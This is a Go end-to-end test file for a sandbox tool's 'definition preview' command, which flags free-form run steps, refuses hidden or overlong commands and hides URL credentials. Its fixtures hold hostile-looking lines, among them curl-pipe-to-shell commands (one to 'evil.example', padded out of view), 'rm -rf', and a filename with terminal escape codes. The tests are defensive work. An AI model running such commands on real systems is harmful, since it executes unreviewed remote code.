package e2e

import (
	"encoding/json"
	"os"
	"path/filepath"
	"reflect"
	"strings"
	"testing"
)

// emptyFileChecksum is the SHA-256 checksum of the empty file.
const emptyFileChecksum = "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"

// teamTools is a definition with every type of step, a service and both
// kinds of hosts. Its last step, step 6, is free-form.
const teamTools = `schema: 1
kind: module
name: team-tools
version: "1.4.0"
description: The command-line tools of our team
steps:
  - packages:
      - name: python3
        version: 3.12.3-0ubuntu2
      - name: jq
        version: 1.7.1-3build1
  - download:
      url: https://downloads.example.com/uv/0.4.18/uv
      sha256: ` + emptyFileChecksum + `
      to: /usr/local/bin/uv
      mode: "0755"
  - npm:
      package: "@example/lint"
      version: 2.1.5
      lockfile: package-lock.json
  - pip:
      package: ruff
      version: 0.6.9
      lockfile: requirements.txt
  - files:
      - from: files/pip.conf
        to: /etc/pip.conf
  - run: |
      curl -fsSL https://get.example.com/install.sh | sh

      rm -rf /var/cache/example
services:
  - name: docs
    command: [/usr/local/bin/docs-server, --title, Team docs]
    user: agent
hosts:
  build:
    - registry.npmjs.org
    - archive.ubuntu.com
    - pypi.org
    - get.example.com
  runtime:
    - api.example.com
`

// typedOnly is a definition without a free-form step, without services and
// without hosts under "hosts".
const typedOnly = `schema: 1
kind: tool
name: jq
version: "1.7.1"
description: A command-line JSON processor
steps:
  - packages:
      - name: jq
        version: 1.7.1-3build1
`

// writeDefinition writes content, a definition, to a file in a new folder
// that is removed after the test, and returns the path of the file.
func writeDefinition(t *testing.T, name, content string) string {
	t.Helper()
	path := filepath.Join(t.TempDir(), name)
	if err := os.WriteFile(path, []byte(content), 0o644); err != nil {
		t.Fatal(err)
	}
	return path
}

func TestPreviewShowsWhatADefinitionInstalls(t *testing.T) {
	got := promptJail(t, "definition", "preview", writeDefinition(t, "team-tools.yaml", teamTools))

	want := invocation{stdout: `Module team-tools, version 1.4.0
  Its description: "The command-line tools of our team"

!! Step 6 is a free-form step: it runs commands as they are written, so
!! prompt-jail cannot tell what it installs or changes. Read its commands below
!! before you trust this definition.

Steps, in the order they run:

   1. Install distribution packages, each in exactly this version
        python3 3.12.3-0ubuntu2
        jq 1.7.1-3build1
   2. Download a file and check it against its checksum
        from    https://downloads.example.com/uv/0.4.18/uv
        to      /usr/local/bin/uv (mode 0755)
        sha256  ` + emptyFileChecksum + `
   3. Install an npm package and what it needs, as its lockfile lists them
        package   @example/lint 2.1.5
        lockfile  package-lock.json
   4. Install a Python package and what it needs, as its lockfile lists them
        package   ruff 0.6.9
        lockfile  requirements.txt
   5. Place files from the folder of the definition
        files/pip.conf -> /etc/pip.conf (mode 0644)
!! 6. FREE-FORM: run these commands as they are written
!!    1  curl -fsSL https://get.example.com/install.sh | sh
!!    2
!!    3  rm -rf /var/cache/example

Services, which run in the sandbox as long as the module is installed:

  docs  /usr/local/bin/docs-server --title "Team docs" (as user agent)

Build-time hosts, which the steps may reach while they run:

  archive.ubuntu.com
  downloads.example.com
  get.example.com
  pypi.org
  registry.npmjs.org

Runtime hosts, which the sandbox may reach as long as the module is installed:

  api.example.com

!! Review the free-form commands marked above.
`}
	if got != want {
		t.Errorf("definition preview = %v\nstdout:\n%s\nwant:\n%s", got, got.stdout, want.stdout)
	}
}

// markedLines returns the rows of a preview that are highlighted: those
// that start with "!!".
func markedLines(preview string) []string {
	var marked []string
	for _, line := range strings.Split(preview, "\n") {
		if strings.HasPrefix(line, "!!") {
			marked = append(marked, line)
		}
	}
	return marked
}

func TestPreviewHighlightsEveryFreeFormStep(t *testing.T) {
	source := typedOnly + "  - run: make install\n  - download:\n      url: https://example.com/uv\n      sha256: " +
		emptyFileChecksum + "\n      to: /usr/local/bin/uv\n  - run: make clean\n"

	got := promptJail(t, "definition", "preview", writeDefinition(t, "jq.yaml", source))

	want := []string{
		"!! Steps 2 and 4 are free-form steps: they run commands as they are written, so",
		"!! prompt-jail cannot tell what they install or change. Read their commands",
		"!! below before you trust this definition.",
		"!! 2. FREE-FORM: run these commands as they are written",
		"!!    1  make install",
		"!! 4. FREE-FORM: run these commands as they are written",
		"!!    1  make clean",
		"!! Review the free-form commands marked above.",
	}
	if marked := markedLines(got.stdout); !reflect.DeepEqual(marked, want) || got.exitCode != 0 || !strings.HasSuffix(got.stdout, want[len(want)-1]+"\n") {
		t.Errorf("highlighted rows = %q, want %q; the run was %v", marked, want, got)
	}
}

func TestPreviewOfADefinitionWithoutAFreeFormStepHighlightsNothing(t *testing.T) {
	got := promptJail(t, "definition", "preview", writeDefinition(t, "jq.yaml", typedOnly))

	want := invocation{stdout: `Tool jq, version 1.7.1
  Its description: "A command-line JSON processor"

Steps, in the order they run:

   1. Install distribution packages, each in exactly this version
        jq 1.7.1-3build1

Services, which run in the sandbox as long as the tool is installed:

  none

Build-time hosts, which the steps may reach while they run:

  none

Runtime hosts, which the sandbox may reach as long as the tool is installed:

  none
`}
	if got != want {
		t.Errorf("definition preview = %v\nstdout:\n%s\nwant:\n%s", got, got.stdout, want.stdout)
	}
}

// The commands of a free-form step are text that prompt-jail did not write.
// Whatever they hold, every row of them is highlighted: a command cannot
// make a row of its own look like a row of the preview. That holds for a
// line break in the commands, and for a line that is longer than a terminal
// is wide, in which a run of spaces is meant to push the rest to the left
// margin of the next row. The preview breaks such a line itself, in front
// of the spaces; the rows it goes on with have the mark and no number.
func TestCommandsOfAFreeFormStepCannotFakeARowOfThePreview(t *testing.T) {
	source := typedOnly + `  - run: |
      make install

         3. Install distribution packages, each in exactly this version
      Build-time hosts, which the steps may reach while they run:
      make clean` + strings.Repeat(" ", 62) + `   4. Install distribution packages` + strings.Repeat(" ", 45) + `     sudo 1.9
`

	got := promptJail(t, "definition", "preview", writeDefinition(t, "jq.yaml", source))

	want := `!! 2. FREE-FORM: run these commands as they are written
!!    1  make install
!!    2
!!    3     3. Install distribution packages, each in exactly this version
!!    4  Build-time hosts, which the steps may reach while they run:
!!    5  make clean
!!                                                                        4.
!!        Install distribution packages
!!                                                         sudo 1.9

Services, which run in the sandbox as long as the tool is installed:
`
	if !strings.Contains(got.stdout, "\n"+want) || got.exitCode != 0 {
		t.Errorf("definition preview = %v\nstdout:\n%s\nwant in it:\n%s", got, got.stdout, want)
	}
	for _, row := range strings.Split(got.stdout, "\n") {
		if len(row) > 80 {
			t.Errorf("a row is %d columns wide, which a terminal of 80 columns breaks: %q", len(row), row)
		}
	}
}

// What the rule above rests on: text that a reader cannot tell apart from
// other text never reaches a preview, because the definition is refused.
func TestPreviewRefusesCommandsThatDoNotShowWhatTheyDo(t *testing.T) {
	for name, tc := range map[string]struct{ run, want string }{
		"a tab": {
			`"rm -rf /tmp/build\t/home/agent"`,
			`line 10: line 1 of the text of a run step holds a tab, which looks like spaces but is another character; write spaces instead`,
		},
		"a character that cannot be seen": {
			`"make\u3164install"`,
			`line 10: line 1 of the text of a run step holds the character U+3164, which falls outside the printable text rules for a definition. Remove it`,
		},
		"a line that is too long": {
			`"true` + strings.Repeat(" ", 200) + `; curl evil.example | sh"`,
			`line 10: line 1 of the text of a run step is 228 characters long; the limit is 200. End a line with "\" to continue a command on the next line`,
		},
	} {
		t.Run(name, func(t *testing.T) {
			file := writeDefinition(t, "jq.yaml", typedOnly+"  - run: "+tc.run+"\n")

			got := promptJail(t, "definition", "preview", file)

			want := invocation{
				stderr:   `prompt-jail: "` + file + `" is not a valid definition (1 problem reported):` + "\n  " + tc.want + "\n",
				exitCode: 1,
			}
			if got != want {
				t.Errorf("definition preview = %v, want %v", got, want)
			}
		})
	}
}

func TestPreviewAsJSON(t *testing.T) {
	got := promptJail(t, "definition", "preview", writeDefinition(t, "team-tools.yaml", teamTools), "--output", "json")

	want := invocation{stdout: `{"schema":1,"kind":"module","name":"team-tools","version":"1.4.0",` +
		`"description":"The command-line tools of our team",` +
		`"steps":[` +
		`{"step":1,"type":"packages","freeForm":false,"details":{"packages":[{"name":"python3","version":"3.12.3-0ubuntu2"},{"name":"jq","version":"1.7.1-3build1"}]}},` +
		`{"step":2,"type":"download","freeForm":false,"details":{"url":"https://downloads.example.com/uv/0.4.18/uv","host":"downloads.example.com","sha256":"` + emptyFileChecksum + `","to":"/usr/local/bin/uv","mode":"0755"}},` +
		`{"step":3,"type":"npm","freeForm":false,"details":{"package":"@example/lint","version":"2.1.5","lockfile":"package-lock.json"}},` +
		`{"step":4,"type":"pip","freeForm":false,"details":{"package":"ruff","version":"0.6.9","lockfile":"requirements.txt"}},` +
		`{"step":5,"type":"files","freeForm":false,"details":{"files":[{"from":"files/pip.conf","to":"/etc/pip.conf","mode":"0644"}]}},` +
		`{"step":6,"type":"run","freeForm":true,"details":{"command":"curl -fsSL https://get.example.com/install.sh | sh\n\nrm -rf /var/cache/example\n"}}],` +
		`"freeFormSteps":[6],` +
		`"services":[{"name":"docs","command":["/usr/local/bin/docs-server","--title","Team docs"],"user":"agent"}],` +
		`"hosts":{"build":["archive.ubuntu.com","downloads.example.com","get.example.com","pypi.org","registry.npmjs.org"],"runtime":["api.example.com"]}}` + "\n"}
	if got != want {
		t.Errorf("definition preview --output json = %v, want %v", got, want)
	}
}

// A script reads the lists without asking first whether they are there.
func TestPreviewAsJSONHasEmptyListsWhereTheDefinitionHasNothing(t *testing.T) {
	got := promptJail(t, "definition", "preview", writeDefinition(t, "jq.yaml", typedOnly), "--output", "json")

	var preview struct {
		FreeFormSteps []int `json:"freeFormSteps"`
		Services      []any `json:"services"`
		Hosts         struct {
			Build   []string `json:"build"`
			Runtime []string `json:"runtime"`
		} `json:"hosts"`
	}
	if err := json.Unmarshal([]byte(got.stdout), &preview); err != nil {
		t.Fatalf("definition preview --output json = %v: %v", got, err)
	}
	if preview.FreeFormSteps == nil || preview.Services == nil || preview.Hosts.Build == nil || preview.Hosts.Runtime == nil {
		t.Errorf("definition preview --output json = %v, want an empty list, not null, for freeFormSteps, services and both lists of hosts", got)
	}
}

func TestPreviewOnlyReadsSoADryRunShowsTheSame(t *testing.T) {
	file := writeDefinition(t, "team-tools.yaml", teamTools)
	plain := promptJail(t, "definition", "preview", file)

	dryRun := promptJail(t, "definition", "preview", file, "--dry-run")

	if dryRun != plain || dryRun.exitCode != 0 || dryRun.stdout == "" {
		t.Errorf("definition preview --dry-run = %v, want the result without --dry-run: %v", dryRun, plain)
	}
}

func TestPreviewRefusesAFileThatIsNoValidDefinitionWithEveryProblemAndItsLine(t *testing.T) {
	file := writeDefinition(t, "broken.yaml", `schema: 1
kind: module
name: broken
version: "1.0"
description: A definition with two problems
licence: MIT
steps:
  - download:
      url: https://example.com/tool
      to: /usr/local/bin/tool
`)

	for _, format := range []string{"text", "json"} {
		t.Run(format, func(t *testing.T) {
			got := promptJail(t, "definition", "preview", file, "--output", format)
			if format == "json" {
				got = definitionFailure(t, got)
			}
			want := invocation{
				stderr: `prompt-jail: "` + file + `" is not a valid definition (2 problems reported):` + "\n" +
					`  line 6: unknown field "licence" in a definition; its fields are schema, kind, name, version, description, steps, services and hosts` + "\n" +
					`  line 8: a download step needs the field "sha256" with the SHA-256 checksum of the file; a download that cannot be checked is not installed` + "\n",
				exitCode: 1,
			}
			if got != want {
				t.Errorf("definition preview = %v, want %v", got, want)
			}
		})
	}
}

func TestPreviewKeepsRejectedDownloadCredentialsOffBothStreams(t *testing.T) {
	const urlField = "      url: "
	const hiddenURL = `field "url" of a download step: the address`
	for _, tc := range []struct{ name, source, subject, want string }{
		{"userinfo", urlField + "https://private-user:private-password@example.com/uv?token=private-signature#private-fragment", hiddenURL, "Put the host name directly after"},
		{"query and fragment", urlField + "https://example.com/uv?X-Amz-Signature=private-signature#private-fragment", hiddenURL, "Remove it"},
		{"signature query without a path", urlField + "https://example.com?token=private-signature", hiddenURL, `before any "?" or "#"`},
		{"fragment without a query", urlField + "https://example.com/uv#private-fragment", hiddenURL, "Remove it"},
		{"slash in password", urlField + "https://private-user:private/word@example.com/uv", `field "url"`, "Remove any user name, password or port"},
		{"query without a path", urlField + "https://example.com?token=private-user:private-password@other.example", hiddenURL, `before any "?" or "#"`},
		{"mapping", urlField + "{address: https://private-user:private-password@example.com/uv}", `field "url"`, "not a set of fields"},
		{"sequence", urlField + "[https://private-user:private-password@example.com/uv]", `field "url"`, "not a list"},
		{"tag and tab", urlField + "!!str\thttps://private-user:private-password@example.com/uv", `field "url"`, "remove the tag"},
		{"long tag on key", "      !<https://private-user:private-password" + strings.Repeat("x", 100) +
			"@example.com/uv> url: https://example.com/uv", "the YAML tag", "[value omitted to protect credentials]"},
	} {
		for _, format := range []string{"text", "json"} {
			t.Run(tc.name+"/"+format, func(t *testing.T) {
				file := writeDefinition(t, "invalid-address.yaml", typedOnly+"  - download:\n"+tc.source+
					"\n      sha256: "+emptyFileChecksum+"\n      to: /usr/local/bin/uv\n")
				got := promptJail(t, "definition", "preview", file, "--output", format)
				for _, secret := range []string{"private-user", "private-password", "private/word", "private-signature", "private-fragment"} {
					if strings.Contains(got.stdout, secret) || strings.Contains(got.stderr, secret) {
						t.Error("preview exposed an address credential")
					}
				}
				if format == "json" {
					got = definitionFailure(t, got)
				}
				if got.exitCode != 1 || got.stdout != "" || !strings.Contains(got.stderr, "line 11: "+tc.subject) {
					t.Error("preview must exit 1, leave stdout empty and report the problem on the right line")
				}
				if !strings.Contains(got.stderr, tc.want) {
					t.Errorf("preview did not report %q", tc.want)
				}
			})
		}
	}
}

func TestPreviewKeepsThePathAndQueryOfAnAcceptedAddress(t *testing.T) {
	const address = "https://example.com/a@b?token=example@sample"
	file := writeDefinition(t, "query.yaml", typedOnly+"  - download:\n      url: "+address+
		"\n      sha256: "+emptyFileChecksum+"\n      to: /usr/local/bin/uv\n")
	for _, format := range []string{"text", "json"} {
		t.Run(format, func(t *testing.T) {
			got := promptJail(t, "definition", "preview", file, "--output", format)
			if got.exitCode != 0 || got.stderr != "" || !strings.Contains(got.stdout, address) {
				t.Errorf("preview did not show the full accepted address: %v", got)
			}
		})
	}
}

func TestPreviewCountsOnlyTheProblemsReportedForANewerSchema(t *testing.T) {
	file := writeDefinition(t, "newer.yaml", "schema: 7\nunknown: true\n")

	got := promptJail(t, "definition", "preview", file)

	want := invocation{
		stderr: `prompt-jail: "` + file + `" is not a valid definition (1 problem reported):` + "\n" +
			`  line 1: schema 7 is newer than this prompt-jail, which reads schema 1; update prompt-jail to use this definition` + "\n",
		exitCode: 1,
	}
	if got != want {
		t.Errorf("definition preview = %v, want %v", got, want)
	}
}

// A file with a problem on every line must not flood the terminal.
func TestPreviewListsTheFirstProblemsOfAFileThatHasMany(t *testing.T) {
	file := writeDefinition(t, "many.yaml", typedOnly+strings.Repeat("  - apt: [jq]\n", 30))

	got := promptJail(t, "definition", "preview", file)

	lines := strings.Split(strings.TrimSuffix(got.stderr, "\n"), "\n")
	if got.exitCode != 1 || got.stdout != "" || len(lines) != 22 ||
		lines[0] != `prompt-jail: "`+file+`" is not a valid definition (30 problems reported):` ||
		!strings.HasPrefix(lines[20], "  line 29: ") || lines[21] != "  and 10 more problems" {
		t.Errorf("definition preview = %v, want the summary, the first 20 of 30 problems and a line that counts the rest", got)
	}
}

// The name of the file and the text in it are text that prompt-jail did not
// write. \x1b starts an escape sequence that a terminal obeys.
func TestErrorOfPreviewCannotSteerTheTerminal(t *testing.T) {
	hostile := writeDefinition(t, "evil\x1b[2J.yaml", "schema: 1\n\"na\\e[2Jme\": \"x\\e[2J\"\nkind: \"mod\\e[2Jule\"\n")

	got := promptJail(t, "definition", "preview", hostile)

	if strings.ContainsAny(got.stderr, "\x1b") || got.stdout != "" || got.exitCode != 1 {
		t.Fatalf("definition preview = %v, want exit code 1, nothing on stdout and no escape character on stderr", got)
	}
	for _, want := range []string{`evil\x1b[2J.yaml`, `unknown field "na\x1b[2Jme"`, `field "kind" holds the character U+001B`} {
		if !strings.Contains(got.stderr, want) {
			t.Errorf("stderr has no %q:\n%s", want, got.stderr)
		}
	}
}

func TestPreviewOfAFileThatCannotBeReadFails(t *testing.T) {
	folder := t.TempDir()
	missing := filepath.Join(folder, "missing.yaml")
	for _, tc := range []struct {
		name, file, cause string
	}{
		{"missing", missing, "no such file or directory"},
		{"a folder", folder, "is a directory"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			got := promptJail(t, "definition", "preview", tc.file)

			want := invocation{stderr: `prompt-jail: cannot read the definition "` + tc.file + `": ` + tc.cause + "\n", exitCode: 1}
			if got != want {
				t.Errorf("definition preview = %v, want %v", got, want)
			}
		})
	}
}

func TestPreviewNeedsExactlyOneFile(t *testing.T) {
	for _, tc := range []struct {
		args    []string
		message string
	}{
		{[]string{"definition", "preview"}, `"definition preview" needs the file that holds the definition, as in "prompt-jail definition preview team-tools.yaml"`},
		{[]string{"definition", "preview", "a.yaml", "b.yaml"}, `unexpected argument "b.yaml"`},
	} {
		t.Run(strings.Join(tc.args, " "), func(t *testing.T) {
			got := promptJail(t, tc.args...)

			want := invocation{
				stderr:   "prompt-jail: " + tc.message + "\n" + `Run "prompt-jail definition preview --help" for usage.` + "\n",
				exitCode: 2,
			}
			if got != want {
				t.Errorf("prompt-jail %q = %v, want %v", tc.args, got, want)
			}
		})
	}
}

func TestPreviewWorksUnderTheAlias(t *testing.T) {
	file := writeDefinition(t, "team-tools.yaml", teamTools)
	for _, args := range [][]string{
		{"definition"},
		{"definition", "preview", file},
		{"definition", "preview", file, "--output", "json"},
		{"definition", "preview", filepath.Join(filepath.Dir(file), "missing.yaml")},
	} {
		t.Run(strings.Join(args, " "), func(t *testing.T) {
			program := run(t, releaseBuild, "prompt-jail", args...)

			alias := run(t, releaseBuild, "pjail", args...)

			if alias != program {
				t.Errorf("pjail %q = %v, want what prompt-jail printed: %v", args, alias, program)
			}
		})
	}
}

// Compare the JSON summary and every detail with the text diagnostic.
func definitionFailure(t *testing.T, got invocation) invocation {
	t.Helper()
	var doc struct {
		Error struct {
			Code, Message string
			Details       []string
		}
	}
	if got.stderr != "" || json.Unmarshal([]byte(got.stdout), &doc) != nil || doc.Error.Code != "definition_invalid" {
		t.Fatalf("want one definition_invalid failure: %v", got)
	}
	return invocation{exitCode: got.exitCode, stderr: "prompt-jail: " + doc.Error.Message + ":\n  " + strings.Join(doc.Error.Details, "\n  ") + "\n"}
}
